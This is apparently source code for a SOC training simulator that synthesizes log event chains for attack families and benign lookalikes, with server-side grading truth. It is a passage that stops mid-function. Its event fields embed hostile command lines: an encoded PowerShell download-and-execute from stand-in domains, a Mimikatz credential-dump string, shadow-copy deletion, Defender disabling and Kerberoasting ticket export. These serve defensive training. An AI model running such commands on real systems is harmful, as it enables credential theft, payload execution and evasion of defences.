import './server-boundary'

// ============================================================
// 50x-upgrade (Part 2.2) — Composable Event-Chain Synthesizers
//
// Every family = one coherent entity graph across ONE estate. Each
// synthesizer emits a TIME-ORDERED chain of NormalizedEvents plus
// server-only ground truth (TP truth chain / BTP benign cause / FP
// trigger explanation). Every malicious family has benign lookalikes
// triggered by the SAME observable behaviour — the analyst must use
// baseline + tickets + out-of-band checks, never the alert title.
//
// Encodings are REAL: Base64, PowerShell -enc UTF-16LE, URL, Hex —
// the Part 4A CyberChef-lite decoder (and hunt queries) can decode
// them byte-for-byte. No placeholder hex blobs.
//
// Truth NEVER enters any field a client can read before verdict:
// the truth payload is carried in the server-only TruthPacket and
// stored in the GradingRecord — same channel the existing engine
// uses. Neutral naming only.
// ============================================================

import {
  type EstateProfile, type NormalizedEvent, type Rng,
  rr, pick, extIp, proxyIp, intIp, iso, fakeHash, rawLogOf, mulberry32, ESTATES,
} from './schema'

export type TruthLabel = 'TP' | 'BTP' | 'FP'
export type SeatBand = 'L1' | 'L2' | 'L3'

export interface ChainSynthesis {
  /** Neutral family id — observable behaviour, never verdict. */
  family: string
  estate: string
  events: NormalizedEvent[]
  truth: { label: TruthLabel; chain: string[]; cause?: string }
  /** Tier-scaling metadata (Part 2.5): which bundle depth this draw is. */
  band: SeatBand
  /** Entities for cross-source coherence checks. */
  entities: { users: string[]; hosts: string[]; ips: string[]; domains: string[] }
}

// ---------------- encoders (REAL, not placeholders) ----------------

export function b64(s: string): string {
  // Node Buffer is server-only-safe: this module never runs client-side.
  return Buffer.from(s, 'utf8').toString('base64')
}
export function psEncUtf16le(s: string): string {
  // powershell -EncodedCommand: Base64 of UTF-16LE bytes — the exact
  // format the CyberChef-lite decoder reverses.
  return Buffer.from(s, 'utf16le').toString('base64')
}
export function urlEnc(s: string): string {
  return encodeURIComponent(s)
}
export function hexEnc(s: string): string {
  return Buffer.from(s, 'utf8').toString('hex')
}

// ---------------- builder helper ----------------

function ev(
  rng: Rng, ts: number, index: string, sourcetype: string,
  category: NormalizedEvent['category'], action: string,
  outcome: NormalizedEvent['outcome'], fields: Partial<NormalizedEvent>,
  opts?: { skewMs?: number; parserStatus?: 'ok' | 'partial' | 'failed'; missing?: string[] },
): NormalizedEvent {
  const skew = opts?.skewMs ?? rr(rng, 40, 900)
  const base: Omit<NormalizedEvent, 'raw_log' | 'parser_status' | 'missing_fields' | 'clock_skew_ms'> = {
    event_id: `EVT-${rr(rng, 100000, 999999)}-${(ts % 86_400_000).toString(36)}`,
    event_ts: iso(ts),
    ingest_ts: iso(ts + skew),
    index, sourcetype, category, action, outcome,
    host: null, user: null, src_ip: null, dst_ip: null, port: null, protocol: null,
    process: null, parent_process: null, cmd_line: null, file_hash: null,
    domain: null, url: null, cloud_account: null, auth_result: null, mail_oauth: null,
    ...fields,
  }
  return {
    ...base,
    raw_log: rawLogOf(base),
    parser_status: opts?.parserStatus ?? 'ok',
    missing_fields: opts?.missing ?? [],
    clock_skew_ms: skew,
  }
}

const SAAS_LOGINS = ['sharepoint.com', 'hr-workday.example.net', 'crm-system.example.com']
const TLD = ['example.com', 'example.net', 'example.io', 'example.org']

// ============================================================
// THE 24 FAMILIES (12 malicious classes + 12 benign lookalikes)
// Each family is a pure function: (rng, estate, anchorTs) -> events.
// ============================================================

export interface SynthFamily {
  id: string
  band: SeatBand
  label: string                       // neutral observable-behaviour label
  make: (rng: Rng, es: EstateProfile, anchor: number) => { events: NormalizedEvent[]; entities: ChainSynthesis['entities'] }
}

// ---- M1. Infostealer -> SaaS login from residential proxy ----
const m_infostealer_saas: SynthFamily = {
  id: 'saas-login-new-ip', band: 'L2',
  label: 'SaaS login success from residential-range address after endpoint file-process burst',
  make: (rng, es, anchor) => {
    const u = pick(rng, es.identities)
    const host = pick(rng, es.workstations)
    const proxy = proxyIp(rng)
    const saas = pick(rng, SAAS_LOGINS)
    const dom = pick(rng, ['docs-refresh.example.com', 'sync-helper.example.net'])
    const encoded = b64(`Invoke-WebRequest https://${dom}/get?a=${rr(rng, 1000, 9999)}`)
    return {
      events: [
        ev(rng, anchor, 'endpoint', 'Sysmon:3', 'endpoint', 'network-connect', 'success',
          { host, user: u, process: 'chrome.exe', dst_ip: extIp(rng), domain: dom, port: 443, protocol: 'tcp' }),
        ev(rng, anchor + 15_000, 'endpoint', 'Sysmon:1', 'endpoint', 'process-create', 'success',
          { host, user: u, process: 'powershell.exe', parent_process: 'chrome.exe',
            cmd_line: `powershell.exe -nop -w hidden -enc ${encoded}` }),
        ev(rng, anchor + 42_000, 'identity', 'EntraID:SignIn', 'identity', 'logon', 'success',
          { user: u, src_ip: proxy, domain: saas, auth_result: 'mfa_satisfied',
            port: 443, protocol: 'tcp' }),
        ev(rng, anchor + 44_000, 'saas', 'M365:Unified', 'saas', 'mail-read', 'success',
          { user: u, src_ip: proxy, domain: saas, mail_oauth: 'bulk mail read (Mail.Read)' }),
      ],
      entities: { users: [u], hosts: [host], ips: [proxy], domains: [dom, saas] },
    }
  },
}

// ---- B1. Benign lookalike: traveling exec, Private Relay/VPN ----
const b_traveling_exec: SynthFamily = {
  id: 'saas-login-travel-ip', band: 'L1',
  label: 'SaaS login success from residential-range address while HR shows approved travel',
  make: (rng, es, anchor) => {
    const u = es.identities.find((x) => es.hr[x]?.status.includes('travel')) ?? es.identities[0]!
    const proxy = proxyIp(rng)
    const saas = pick(rng, SAAS_LOGINS)
    return {
      events: [
        ev(rng, anchor - 86_400_000, 'identity', 'EntraID:SignIn', 'identity', 'logon', 'success',
          { user: u, src_ip: proxy, domain: saas, auth_result: 'mfa_satisfied' }),
        ev(rng, anchor - 3_600_000, 'identity', 'EntraID:SignIn', 'identity', 'logon', 'success',
          { user: u, src_ip: proxy, domain: saas, auth_result: 'mfa_satisfied' }),
        ev(rng, anchor, 'identity', 'EntraID:SignIn', 'identity', 'logon', 'success',
          { user: u, src_ip: proxy, domain: saas, auth_result: 'mfa_satisfied' }),
        ev(rng, anchor + 300_000, 'email', 'M365:MailboxAudit', 'email', 'mail-rule-change', 'success',
          { user: u, domain: saas, mail_oauth: 'signature edit only' }),
      ],
      entities: { users: [u], hosts: [], ips: [proxy], domains: [saas] },
    }
  },
}

// ---- M2. Helpdesk social-engineering -> signed RMM ----
const m_helpdesk_rmm: SynthFamily = {
  id: 'rmm-install-new-host', band: 'L2',
  label: 'Signed RMM binary executed on host after helpdesk call and credential reset',
  make: (rng, es, anchor) => {
    const u = pick(rng, es.identities)
    const host = pick(rng, es.workstations)
    const tool = pick(rng, ['ScreenConnect.Client.exe', 'AnyDesk.exe', 'QuickAssist.exe'])
    const helpdeskAgent = pick(rng, es.identities.filter((x) => !es.admins.includes(x)))
    return {
      events: [
        ev(rng, anchor, 'voice', 'Voice:CallLog', 'voice', 'helpdesk-inbound', 'success',
          { user: u, host, domain: 'helpdesk', mail_oauth: `caller claimed identity ${u}; agent ${helpdeskAgent}` }),
        ev(rng, anchor + 240_000, 'identity', 'EntraID:SignIn', 'identity', 'credential-reset', 'success',
          { user: u, host, auth_result: 'success', cloud_account: 'entra' }),
        ev(rng, anchor + 300_000, 'endpoint', 'Sysmon:1', 'endpoint', 'process-create', 'success',
          { host, user: u, process: tool, parent_process: 'explorer.exe',
            cmd_line: `"C:\\Users\\${u}\\Downloads\\${tool}" /quiet`, file_hash: fakeHash(rng),
            domain: pick(rng, [`cdn.${tool.split('.')[0]!.toLowerCase()}.example.net`]) }),
        ev(rng, anchor + 330_000, 'endpoint', 'Sysmon:3', 'endpoint', 'network-connect', 'success',
          { host, process: tool, dst_ip: extIp(rng), port: 443, protocol: 'tcp' }),
        ev(rng, anchor + 600_000, 'endpoint', 'Sysmon:10', 'endpoint', 'process-manipulate', 'success',
          { host, user: u, process: tool, cmd_line: 'remote session granted: full control' }),
      ],
      entities: { users: [u, helpdeskAgent], hosts: [host], ips: [], domains: [] },
    }
  },
}

// ---- B2. Benign lookalike: ticketed RMM session ----
const b_ticketed_rmm: SynthFamily = {
  id: 'rmm-install-ticketed', band: 'L1',
  label: 'Signed RMM binary executed on host with matching helpdesk ticket and approver',
  make: (rng, es, anchor) => {
    const u = pick(rng, es.identities)
    const host = pick(rng, es.workstations)
    const tool = pick(rng, es.approvedTools)
    const bin = tool.includes('ScreenConnect') ? 'ScreenConnect.Client.exe' : tool.includes('AnyDesk') ? 'AnyDesk.exe' : 'QuickAssist.exe'
    return {
      events: [
        ev(rng, anchor - 900_000, 'admin', 'ServiceDesk:Ticket', 'admin', 'ticket-create', 'success',
          { user: u, host, domain: 'SD-48213: outlook crash, remote assist requested; approved by ' + pick(rng, es.admins) }),
        ev(rng, anchor, 'endpoint', 'Sysmon:1', 'endpoint', 'process-create', 'success',
          { host, user: u, process: bin, parent_process: 'explorer.exe', file_hash: fakeHash(rng),
            cmd_line: `"C:\\Program Files\\${bin}" --ticket SD-48213` }),
        ev(rng, anchor + 120_000, 'endpoint', 'Sysmon:3', 'endpoint', 'network-connect', 'success',
          { host, process: bin, dst_ip: extIp(rng), port: 443, protocol: 'tcp' }),
      ],
      entities: { users: [u], hosts: [host], ips: [], domains: [] },
    }
  },
}

// ---- M3. Device-code phishing / OAuth consent abuse ----
const m_device_code_phish: SynthFamily = {
  id: 'oauth-consent-new-app', band: 'L2',
  label: 'OAuth consent granted to unverified app with mail and file scopes',
  make: (rng, es, anchor) => {
    const u = pick(rng, es.identities)
    const appName = pick(rng, ['PDF Sign Pro', 'Docu Sync', 'SmartCalendar+', 'InboxTidy'])
    const appDom = `${appName.toLowerCase().replace(/[^a-z]/g, '')}.${pick(rng, TLD)}`
    return {
      events: [
        ev(rng, anchor, 'email', 'M365:Delivery', 'email', 'mail-delivery', 'success',
          { user: u, domain: appDom, mail_oauth: 'message contained device code + link' }),
        ev(rng, anchor + 180_000, 'saas', 'EntraID:Audit', 'saas', 'oauth-consent', 'success',
          { user: u, domain: appDom, cloud_account: 'entra',
            mail_oauth: `consent granted: Mail.Read, Files.Read.All; app unverified` }),
        ev(rng, anchor + 195_000, 'saas', 'M365:Unified', 'saas', 'mail-read', 'success',
          { user: u, src_ip: extIp(rng), domain: appDom, mail_oauth: 'graph api bulk read (app permissions)' }),
        ev(rng, anchor + 240_000, 'cloud', 'Azure:Activity', 'cloud', 'token-issued', 'success',
          { user: u, cloud_account: 'entra', domain: appDom, url: `login.microsoftonline.com/consent/${rr(rng, 1000, 9999)}` }),
      ],
      entities: { users: [u], hosts: [], ips: [], domains: [appDom] },
    }
  },
}

// ---- B3. Benign lookalike: sanctioned SSO app rollout ----
const b_sanctioned_app: SynthFamily = {
  id: 'oauth-consent-sanctioned', band: 'L1',
  label: 'OAuth consent granted to verified publisher app announced by change ticket',
  make: (rng, es, anchor) => {
    const u = pick(rng, es.identities)
    const cr = `CR-${rr(rng, 3000, 3999)}`
    return {
      events: [
        ev(rng, anchor - 86_400_000, 'admin', 'ServiceDesk:Change', 'admin', 'change-create', 'success',
          { user: u, domain: `${cr}: roll out DocuSign official connector; window Mon 02:00-04:00; approver ${pick(rng, es.admins)}` }),
        ev(rng, anchor, 'saas', 'EntraID:Audit', 'saas', 'oauth-consent', 'success',
          { user: u, cloud_account: 'entra', domain: 'docusign.example.com',
            mail_oauth: 'consent granted: Mail.Read; verified publisher DocuSign Inc.' }),
      ],
      entities: { users: [u], hosts: [], ips: [], domains: ['docusign.example.com'] },}
  },
}

// ---- M4. NHI: leaked PAT / CI-CD OIDC abuse ----
const m_nhi_leaked_pat: SynthFamily = {
  id: 'pat-use-new-scope', band: 'L3',
  label: 'Service PAT used from new network range with privilege-escalating repo action',
  make: (rng, es, anchor) => {
    const acct = pick(rng, es.serviceAccounts)
    const repo = pick(rng, ['payments-api', 'identity-svc', 'ledger-worker'])
    const newIp = extIp(rng)
    return {
      events: [
        ev(rng, anchor - 5_400_000, 'cloud', 'GitHub:Audit', 'cloud', 'repo-clone', 'success',
          { user: acct, src_ip: intIp(rng, es), domain: 'github.enterprise.local', cloud_account: acct }),
        ev(rng, anchor, 'cloud', 'GitHub:Audit', 'cloud', 'repo-clone', 'success',
          { user: acct, src_ip: newIp, domain: 'github.enterprise.local', cloud_account: acct,
            mail_oauth: 'PAT scope: repo, workflow' }),
        ev(rng, anchor + 60_000, 'cloud', 'GitHub:Audit', 'cloud', 'workflow-modify', 'success',
          { user: acct, src_ip: newIp, domain: 'github.enterprise.local',
            cmd_line: `.github/workflows/deploy.yml: secrets dump step added`, cloud_account: acct }),
        ev(rng, anchor + 90_000, 'cloud', 'GitHub:Audit', 'cloud', 'secret-read', 'success',
          { user: acct, src_ip: newIp, domain: 'github.enterprise.local',
            mail_oauth: 'secrets read: PROD_DB_PASSWORD, PAYMENT_HMAC_KEY', cloud_account: acct }),
      ],
      entities: { users: [acct], hosts: [], ips: [newIp], domains: ['github.enterprise.local'] },}
  },
}

// ---- B4. Benign lookalike: terraform IAM release ----
const b_terraform_iam: SynthFamily = {
  id: 'pat-use-terraform', band: 'L2',
  label: 'Service PAT used by infrastructure release pipeline per change ticket',
  make: (rng, es, anchor) => {
    const acct = pick(rng, es.serviceAccounts)
    const cr = `CR-${rr(rng, 4000, 4999)}`
    return {
      events: [
        ev(rng, anchor - 3_600_000, 'admin', 'ServiceDesk:Change', 'admin', 'change-create', 'success',
          { user: acct, domain: `${cr}: terraform IAM release v1.19.3; window 22:00-23:30; approver ${pick(rng, es.admins)}` }),
        ev(rng, anchor, 'cloud', 'AWS:CloudTrail', 'cloud', 'iam-policy-attach', 'success',
          { user: acct, src_ip: intIp(rng, es), cloud_account: acct,
            cmd_line: 'terraform apply: 3 policy attachments, 1 role created', domain: 'aws.example.local' }),
        ev(rng, anchor + 120_000, 'cloud', 'AWS:CloudTrail', 'cloud', 'iam-policy-attach', 'success',
          { user: acct, src_ip: intIp(rng, es), cloud_account: acct, domain: 'aws.example.local' }),
      ],
      entities: { users: [acct], hosts: [], ips: [], domains: ['aws.example.local'] },}
  },
}

// ---- M5. Shadow AI / personal-cloud exfil ----
const m_shadow_ai_exfil: SynthFamily = {
  id: 'upload-new-cloud-domain', band: 'L2',
  label: 'Bulk document upload to personal cloud storage domain outside sanctioned list',
  make: (rng, es, anchor) => {
    const u = pick(rng, es.identities)
    const host = pick(rng, es.workstations)
    const dom = pick(rng, ['my-drive-mirror.example.net', 'notion-copy.example.io', 'gpt-helper.example.com'])
    const files = rr(rng, 40, 400)
    return {
      events: [
        ev(rng, anchor, 'endpoint', 'Sysmon:3', 'endpoint', 'network-connect', 'success',
          { host, user: u, process: 'chrome.exe', dst_ip: extIp(rng), domain: dom, port: 443, protocol: 'tcp' }),
        ev(rng, anchor + 5_000, 'web', 'Proxy:Web', 'web', 'http-post', 'success',
          { host, user: u, src_ip: intIp(rng, es), domain: dom,
            url: `https://${dom}/upload?n=${files}`, protocol: 'https' }),
        ev(rng, anchor + 20_000, 'data_access', 'DLP:Inspect', 'data_access', 'bulk-upload', 'success',
          { host, user: u, domain: dom, mail_oauth: `${files} files, 2.1 GB, types: .docx .pdf .xlsx` }),
        ev(rng, anchor + 60_000, 'web', 'Proxy:Web', 'web', 'http-post', 'success',
          { host, user: u, domain: dom, url: `https://${dom}/api/chat (prompt: summarize merger deck)` }),
      ],
      entities: { users: [u], hosts: [host], ips: [], domains: [dom] },}
  },
}

// ---- B5. Benign lookalike: sanctioned SaaS file sync ----
const b_sanctioned_sync: SynthFamily = {
  id: 'upload-sanctioned-sync', band: 'L1',
  label: 'Document sync to sanctioned corporate storage with steady per-user baseline',
  make: (rng, es, anchor) => {
    const u = pick(rng, es.identities)
    const host = pick(rng, es.workstations)
    return {
      events: [
        ev(rng, anchor - 7_200_000, 'web', 'Proxy:Web', 'web', 'http-post', 'success',
          { host, user: u, domain: 'northwind-share.example.com', url: 'https://northwind-share.example.com/sync' }),
        ev(rng, anchor, 'web', 'Proxy:Web', 'web', 'http-post', 'success',
          { host, user: u, domain: 'northwind-share.example.com', url: 'https://northwind-share.example.com/sync' }),
        ev(rng, anchor + 120_000, 'web', 'Proxy:Web', 'web', 'http-post', 'success',
          { host, user: u, domain: 'northwind-share.example.com', url: 'https://northwind-share.example.com/sync' }),
      ],
      entities: { users: [u], hosts: [host], ips: [], domains: ['northwind-share.example.com'] },}
  },
}

// ---- M6. AiTM token replay ----
const m_aitm_replay: SynthFamily = {
  id: 'session-token-replay', band: 'L2',
  label: 'Session cookie replayed from new ASN minutes after portal login',
  make: (rng, es, anchor) => {
    const u = pick(rng, es.identities)
    const attackerIp = extIp(rng)
    const corp = intIp(rng, es)
    return {
      events: [
        ev(rng, anchor, 'identity', 'Proxy:Access', 'identity', 'logon', 'success',
          { user: u, src_ip: corp, domain: 'portal.' + es.domain, auth_result: 'mfa_satisfied' }),
        ev(rng, anchor + 420_000, 'identity', 'Proxy:Access', 'identity', 'logon', 'success',
          { user: u, src_ip: attackerIp, domain: 'portal.' + es.domain, auth_result: 'mfa_satisfied',
            mail_oauth: 'session cookie reuse: no fresh MFA' }),
        ev(rng, anchor + 425_000, 'identity', 'EntraID:SignIn', 'identity', 'logon', 'success',
          { user: u, src_ip: attackerIp, domain: 'portal.' + es.domain, auth_result: 'mfa_satisfied' }),
        ev(rng, anchor + 600_000, 'admin', 'EntraID:Audit', 'admin', 'mfa-method-change', 'success',
          { user: u, src_ip: attackerIp, mail_oauth: 'new MFA method added: authenticator-tp' }),
      ],
      entities: { users: [u], hosts: [], ips: [corp, attackerIp], domains: ['portal.' + es.domain] },}
  },
}

// ---- M7. Password spray -> success ----
const m_password_spray: SynthFamily = {
  id: 'logon-failure-burst-then-success', band: 'L1',
  label: 'Distributed logon failure burst across accounts then one success',
  make: (rng, es, anchor) => {
    const winner = pick(rng, es.identities)
    const sprayIp = extIp(rng)
    const events: NormalizedEvent[] = []
    for (let i = 0; i < rr(rng, 25, 60); i++) {
      const u = pick(rng, es.identities)
      events.push(ev(rng, anchor + i * 2000, 'identity', 'EntraID:SignIn', 'identity', 'logon', 'failure',
        { user: u, src_ip: sprayIp, domain: 'login.' + es.domain, auth_result: 'failure' }))
    }
    events.push(ev(rng, anchor + 140_000, 'identity', 'EntraID:SignIn', 'identity', 'logon', 'success',
      { user: winner, src_ip: sprayIp, domain: 'login.' + es.domain, auth_result: 'mfa_satisfied' }))
    return {
      events,
      entities: { users: [winner], hosts: [], ips: [sprayIp], domains: ['login.' + es.domain] },}
  },
}

// ---- B6. Benign lookalike: authorized scanner ----
const b_authed_scanner: SynthFamily = {
  id: 'logon-failure-burst-scanner', band: 'L1',
  label: 'Logon failure burst from authorized vulnerability scanner per change ticket',
  make: (rng, es, anchor) => {
    const scanIp = intIp(rng, es)
    const cr = `CR-${rr(rng, 5000, 5999)}`
    const events: NormalizedEvent[] = []
    for (let i = 0; i < rr(rng, 30, 80); i++) {
      const u = pick(rng, es.identities)
      events.push(ev(rng, anchor + i * 1500, 'identity', 'EntraID:SignIn', 'identity', 'logon', 'failure',
        { user: u, src_ip: scanIp, domain: 'login.' + es.domain, auth_result: 'failure' }))
    }
    events.unshift(ev(rng, anchor - 3_600_000, 'admin', 'ServiceDesk:Change', 'admin', 'change-create', 'success',
      { user: 'scanner', src_ip: scanIp, domain: `${cr}: quarterly auth scanner run; window 02:00-05:00; approver ${pick(rng, es.admins)}` }))
    return {
      events,
      entities: { users: [], hosts: [], ips: [scanIp], domains: [] },}
  },
}

// ---- M8. LSASS / credential access ----
const m_lsass_access: SynthFamily = {
  id: 'lsass-access-by-new-tool', band: 'L2',
  label: 'Credential-store access by unsigned binary from script interpreter',
  make: (rng, es, anchor) => {
    const host = pick(rng, es.workstations)
    const u = pick(rng, es.identities)
    const payload = b64(`sekurlsa::logonpasswords exit`)
    return {
      events: [
        ev(rng, anchor, 'endpoint', 'Sysmon:1', 'endpoint', 'process-create', 'success',
          { host, user: u, process: 'rundll32.exe', parent_process: 'cmd.exe',
            cmd_line: `rundll32.exe C:\\Users\\Public\\m64.dll,Start -enc ${payload}` }),
        ev(rng, anchor + 5000, 'endpoint', 'Sysmon:10', 'endpoint', 'process-access', 'success',
          { host, user: u, process: 'rundll32.exe', cmd_line: 'GrantedAccess 0x1010; Target lsass.exe' }),
        ev(rng, anchor + 30_000, 'endpoint', 'Sysmon:1', 'endpoint', 'process-create', 'success',
          { host, user: u, process: 'cmd.exe', parent_process: 'rundll32.exe',
            cmd_line: `cmd.exe /c whoami > \\\\${pick(rng, es.servers)}\\share\\o.txt` }),
      ],
      entities: { users: [u], hosts: [host], ips: [], domains: [] },}
  },
}

// ---- M9. LOLBins with REAL encoded command lines ----
const m_lolbin_encoded: SynthFamily = {
  id: 'encoded-command-download', band: 'L2',
  label: 'Encoded command execution downloading payload from documentation-range address',
  make: (rng, es, anchor) => {
    const host = pick(rng, es.workstations)
    const u = pick(rng, es.identities)
    const c2 = pick(rng, ['update-check.example.net', 'cdn-metrics.example.com'])
    const c2ip = extIp(rng)
    const download = `IEX((New-Object Net.WebClient).DownloadString('https://${c2}/s.ps1'))`
    return {
      events: [
        ev(rng, anchor, 'endpoint', 'Sysmon:1', 'endpoint', 'process-create', 'success',
          { host, user: u, process: 'powershell.exe', parent_process: 'winword.exe',
            cmd_line: `powershell.exe -enc ${psEncUtf16le(download)}` }),
        ev(rng, anchor + 8000, 'endpoint', 'Sysmon:3', 'endpoint', 'network-connect', 'success',
          { host, user: u, process: 'powershell.exe', dst_ip: c2ip, domain: c2, port: 443, protocol: 'tcp' }),
        ev(rng, anchor + 15_000, 'endpoint', 'Sysmon:11', 'endpoint', 'file-create', 'success',
          { host, user: u, process: 'powershell.exe', file_hash: fakeHash(rng),
            cmd_line: 'C:\\Users\\Public\\stage2.ps1' }),
      ],
      entities: { users: [u], hosts: [host], ips: [c2ip], domains: [c2] },}
  },
}

// ---- B7. Benign lookalike: SCCM Patch Tuesday script ----
const b_sccm_patch: SynthFamily = {
  id: 'encoded-command-sccm', band: 'L1',
  label: 'Encoded maintenance script from SCCM server with matching change window',
  make: (rng, es, anchor) => {
    const sccm = pick(rng, es.servers)
    const u = pick(rng, es.admins)
    const cmd = `Invoke-CMSoftwareUpdate -CollectionName 'Workstations'`
    const cr = `CR-${rr(rng, 6000, 6999)}`
    return {
      events: [
        ev(rng, anchor - 7_200_000, 'admin', 'ServiceDesk:Change', 'admin', 'change-create', 'success',
          { user: u, host: sccm, domain: `${cr}: Patch Tuesday rollout; window Wed 01:00-05:00; approver ${pick(rng, es.admins)}` }),
        ev(rng, anchor, 'endpoint', 'Sysmon:1', 'endpoint', 'process-create', 'success',
          { host: sccm, user: u, process: 'powershell.exe', parent_process: 'ccmexec.exe',
            cmd_line: `powershell.exe -enc ${psEncUtf16le(cmd)}` }),
        ev(rng, anchor + 300_000, 'endpoint', 'Sysmon:2', 'endpoint', 'file-time-change', 'success',
          { host: sccm, user: u, process: 'TiWorker.exe', cmd_line: 'WU cache maintenance' }),
      ],
      entities: { users: [u], hosts: [sccm], ips: [], domains: [] },}
  },
}

// ---- M10. Kerberoasting ----
const m_kerberoast: SynthFamily = {
  id: 'kerberos-request-volume-anomaly', band: 'L3',
  label: 'Kerberos service-ticket request volume from single host against service accounts',
  make: (rng, es, anchor) => {
    const host = pick(rng, es.workstations)
    const u = pick(rng, es.identities)
    const events: NormalizedEvent[] = []
    for (const svc of es.serviceAccounts) {
      events.push(ev(rng, anchor + rr(rng, 0, 60_000), 'identity', 'DC:Security', 'identity', 'kerberos-tgs', 'success',
        { host, user: u, src_ip: intIp(rng, es), dst_ip: intIp(rng, es), protocol: 'tcp', port: 88,
          cmd_line: `TGS requested: ${svc} (encryption: RC4-HMAC)` }))
    }
    events.push(ev(rng, anchor + 120_000, 'endpoint', 'Sysmon:1', 'endpoint', 'process-create', 'success',
      { host, user: u, process: 'powershell.exe', parent_process: 'powershell.exe',
        cmd_line: `powershell.exe -enc ${psEncUtf16le('Get-DomainSPNTicket -OutputFile C:\\Users\\Public\\t.txt')}` }))
    return {
      events,
      entities: { users: [u], hosts: [host], ips: [], domains: [] },}
  },
}

// ---- M11. Lateral movement (SMB/WinRM + remote service) ----
const m_lateral_smb: SynthFamily = {
  id: 'remote-service-create-host-pair', band: 'L3',
  label: 'Remote service creation and admin-share write between workstation and server',
  make: (rng, es, anchor) => {
    const src = pick(rng, es.workstations)
    const dst = pick(rng, es.servers)
    const u = pick(rng, es.identities)
    return {
      events: [
        ev(rng, anchor, 'endpoint', 'Sysmon:3', 'endpoint', 'network-connect', 'success',
          { host: src, user: u, dst_ip: intIp(rng, es), port: 445, protocol: 'smb' }),
        ev(rng, anchor + 20_000, 'endpoint', 'Sysmon:17', 'endpoint', 'service-create', 'success',
          { host: dst, user: u, process: 'services.exe', cmd_line: 'SvcName: UpdaterHelper; binPath: cmd /c powershell -enc ' + psEncUtf16le('whoami') }),
        ev(rng, anchor + 40_000, 'endpoint', 'Sysmon:11', 'endpoint', 'file-create', 'success',
          { host: dst, user: u, process: 'svchost.exe', file_hash: fakeHash(rng), cmd_line: '\\\\ADMIN$\\temp\\h.exe' }),
        ev(rng, anchor + 90_000, 'endpoint', 'Sysmon:3', 'endpoint', 'network-connect', 'success',
          { host: dst, user: u, process: 'h.exe', dst_ip: extIp(rng), port: 8443, protocol: 'tcp' }),
      ],
      entities: { users: [u], hosts: [src, dst], ips: [], domains: [] },}
  },
}

// ---- M12. Ransomware staging + exfil ----
const m_ransomware_staging: SynthFamily = {
  id: 'mass-file-rename-and-exfil', band: 'L3',
  label: 'Mass file-write burst, shadow-copy deletion, and archive exfiltration from server',
  make: (rng, es, anchor) => {
    const host = pick(rng, es.servers)
    const u = pick(rng, es.serviceAccounts)
    const c2 = extIp(rng)
    const events: NormalizedEvent[] = []
    for (let i = 0; i < rr(rng, 6, 12); i++) {
      events.push(ev(rng, anchor + i * 400, 'endpoint', 'Sysmon:11', 'endpoint', 'file-write', 'success',
        { host, user: u, process: 'sysprep.exe', cmd_line: `C:\\data\\file${i}.docx.encrypted-${rr(rng, 100, 999)}` }))
    }
    events.push(ev(rng, anchor + 10_000, 'endpoint', 'Sysmon:1', 'endpoint', 'process-create', 'success',
      { host, user: u, process: 'vssadmin.exe', parent_process: 'cmd.exe',
        cmd_line: 'vssadmin.exe delete shadows /all /quiet' }))
    events.push(ev(rng, anchor + 30_000, 'endpoint', 'Sysmon:3', 'endpoint', 'network-connect', 'success',
      { host, user: u, process: 'sysprep.exe', dst_ip: c2, port: 443, protocol: 'tcp',
        cmd_line: 'upload: backup-2026.7z (3.4 GB)' }))
    return {
      events,
      entities: { users: [u], hosts: [host], ips: [c2], domains: [] },}
  },
}

// ---- M13. Silent-source outage (FN mechanic) ----
const m_silent_source: SynthFamily = {
  id: 'edr-agent-telemetry-gap', band: 'L2',
  label: 'Endpoint telemetry gap after agent tampering — events resume with config drift',
  make: (rng, es, anchor) => {
    const host = pick(rng, es.workstations)
    const u = pick(rng, es.identities)
    return {
      events: [
        ev(rng, anchor - 600_000, 'endpoint', 'Sysmon:1', 'endpoint', 'process-create', 'success',
          { host, user: u, process: 'cmd.exe', parent_process: 'userinit.exe',
            cmd_line: `cmd.exe /c sc config WinDefend start=disabled` }),
        ev(rng, anchor - 300_000, 'admin', 'Health:Source', 'admin', 'source-silent', 'unknown',
          { host, domain: 'Sysmon forwarder silent', parser_status: 'ok',
            mail_oauth: 'no events for 12 minutes', missing_fields: ['user', 'src_ip'] }),
        ev(rng, anchor, 'endpoint', 'Sysmon:1', 'endpoint', 'process-create', 'success',
          { host, user: u, process: 'unknown.exe', parent_process: 'services.exe', file_hash: fakeHash(rng),
            cmd_line: 'recovered telemetry: process tree shows gap' }),
      ],
      entities: { users: [u], hosts: [host], ips: [], domains: [] },}
  },
}

// ---- B8. Benign lookalike: host reboot/maintenance gap ----
const b_maintenance_gap: SynthFamily = {
  id: 'edr-agent-maintenance-gap', band: 'L1',
  label: 'Endpoint telemetry gap during ticketed maintenance reboot',
  make: (rng, es, anchor) => {
    const host = pick(rng, es.workstations)
    const cr = `CR-${rr(rng, 7000, 7999)}`
    return {
      events: [
        ev(rng, anchor - 7_200_000, 'admin', 'ServiceDesk:Change', 'admin', 'change-create', 'success',
          { host, domain: `${cr}: firmware update + reboot; window 23:00-01:00; approver ${pick(rng, es.admins)}` }),
        ev(rng, anchor - 600_000, 'admin', 'Health:Source', 'admin', 'source-silent', 'unknown',
          { host, domain: 'Sysmon forwarder silent', mail_oauth: 'no events for 9 minutes', missing_fields: ['user'] }),
        ev(rng, anchor, 'endpoint', 'Sysmon:12', 'endpoint', 'registry-edit', 'success',
          { host, user: 'SYSTEM', process: 'TiWorker.exe', cmd_line: 'firmware registry keys updated' }),
      ],
      entities: { users: [], hosts: [host], ips: [], domains: [] },}
  },
}

// ---- Intel traps ----
// T1. Clean malicious infra (0/90 AV, <24h domain)
const m_clean_infra: SynthFamily = {
  id: 'new-domain-mail-link', band: 'L2',
  label: 'Fresh domain linked from finance-themed mail with no intel record',
  make: (rng, es, anchor) => {
    const salesOrCompliance = es.identities.filter((x) => es.hr[x]?.role.includes('Sales') || es.hr[x]?.role.includes('Compliance'))
    const u = salesOrCompliance.length ? pick(rng, salesOrCompliance) : pick(rng, es.identities)
    const dom = `invoice-portal-${rr(rng, 100, 999)}.${pick(rng, TLD)}`
    return {
      events: [
        ev(rng, anchor, 'email', 'M365:Delivery', 'email', 'mail-delivery', 'success',
          { user: u, domain: dom, mail_oauth: 'subject: overdue invoice; 1 link' }),
        ev(rng, anchor + 300_000, 'web', 'Proxy:Web', 'web', 'http-get', 'success',
          { user: u, src_ip: intIp(rng, es), domain: dom, url: `https://${dom}/portal` }),
        ev(rng, anchor + 310_000, 'identity', 'EntraID:SignIn', 'identity', 'logon', 'failure',
